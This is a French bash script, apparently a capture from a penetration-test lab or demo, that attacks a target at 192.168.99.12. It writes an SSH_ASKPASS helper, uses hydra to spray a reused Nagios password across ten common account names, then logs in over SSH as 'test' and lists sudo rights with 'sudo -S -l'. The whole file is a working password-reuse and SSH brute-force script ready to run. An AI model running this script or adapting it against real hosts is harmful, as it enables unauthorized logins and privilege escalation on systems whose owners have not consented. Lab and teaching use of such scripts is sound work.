#!/usr/bin/env bash
# Capture 04 — réutilisation du mot de passe en SSH et droits sudo de test (exécution réelle).
# Prérequis : SSH_PASS (ou NAGIOS_PASS) dans l'environnement.
set -euo pipefail
TARGET="${TARGET:-192.168.99.12}"
SSH_PASS="${SSH_PASS:-${NAGIOS_PASS:-}}"
: "${SSH_PASS:?définir SSH_PASS}"
ASKPASS="$(mktemp /tmp/askpass-afficher-XXXXXX.sh)"
USERS="$(mktemp /tmp/users-afficher-XXXXXX.txt)"
trap 'rm -f "${ASKPASS}" "${USERS}"' EXIT
printf '#!/bin/sh\nprintf "%%s\\n" "%s"\n' "${SSH_PASS}" > "${ASKPASS}"
chmod 700 "${ASKPASS}"
export SSH_ASKPASS="${ASKPASS}" SSH_ASKPASS_REQUIRE=force
printf '%s\n' root ubuntu admin wazuh nagios nagiosadmin user test debian kali > "${USERS}"
printf '\033[H\033[2J'
echo "=== 21-18 · 04 — Réutilisation du mot de passe : SSH test + sudo ==="
echo "\$ hydra -L 10_comptes.txt -p '<mot de passe Nagios>' -t 4 -f ssh://${TARGET}"
hydra -L "${USERS}" -p "${SSH_PASS}" -t 4 -f -I "ssh://${TARGET}" 2>&1 \
  | sed -E 's/(password: ).*/\1<masqué>/' \
  | grep -E '^\[(22|STATUS)\]|of 1 target|^Hydra .* finished' || true
echo
echo "\$ ssh test@${TARGET} 'id; groups; getent group sudo'"
setsid -w ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no -o ConnectTimeout=8 \
  "test@${TARGET}" 'id; groups; getent group sudo' 2>/dev/null || true
echo "\$ sudo -S -l"
printf '%s\n' "${SSH_PASS}" | setsid -w ssh -o StrictHostKeyChecking=no \
  -o UserKnownHostsFile=/dev/null -o PreferredAuthentications=password \
  -o PubkeyAuthentication=no -o ConnectTimeout=8 "test@${TARGET}" "sudo -S -l" 2>/dev/null \
  | sed -E '1s/^\[sudo\].*$/\[sudo\] mot de passe saisi (masqué)/' | tail -n 7 || true
